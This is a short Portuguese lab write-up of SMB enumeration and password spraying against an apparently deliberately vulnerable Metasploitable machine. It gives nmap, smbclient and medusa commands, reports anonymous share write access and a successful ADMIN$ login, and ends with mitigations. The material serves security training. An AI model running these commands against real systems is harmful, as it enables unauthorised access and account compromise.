# 4. Enumeração SMB e password spraying

## Enumeração do SMB

Para obter informações do sistema e do server, compartilhamentos disponíveis e configurações de segurança:

```bash
nmap --script smb-os-discovery,smb-enum-shares,smb-security-mode -p 139,445 192.168.56.101
```
##Listar compartimentos com o smbclient

```bash
smbclient -L //192.168.56.101 -N
```

##Acesso anônimo ao compartilhamento tmp

```bash
smbclient //192.168.56.101/tmp -N
```

Consegui acessar anônimo e consegui verificar os itens das pastas pelo comando ls.

##Teste de escrita no compartilhamento tmp

```bash 
echo "Teste de escrita SMB" > teste-smb.txt
smbclient //192.168.56.101/tmp -N
put teste-smb.txt
```

Upload realizado com sucesso.

##Enumerar usuários com nmap

```bash
nmap --script smb-enum-users -p 445 192.168.56.101
```

Foram identificadas as 35 contas no domínio metasploitable

As contas sem a indicação de desabilitação eram?

msfadmin e users

##Password Spraying

Criar a lista de users pelo nano
criar Senhas candidatas

```bash
medusa -h 192.168.56.101 -U smb-users.txt -p msfadmin -M smbnt -m GROUP:LOCAL -t 1 -f
```

Resultado: SUCCESS (ADMIN$ - Access Allowed)


## Mitigações

- MFA onde aplicável;
- senhas únicas e resistentes a adivinhação;
- bloqueio inteligente e limitação de taxa, calibrados para evitar negação de serviço;
- monitoramento de falhas distribuídas entre várias contas;
- restringir SMB por firewall e segmentação;
- desabilitar SMBv1 quando não for necessário;
- remover compartilhamentos e permissões excessivas.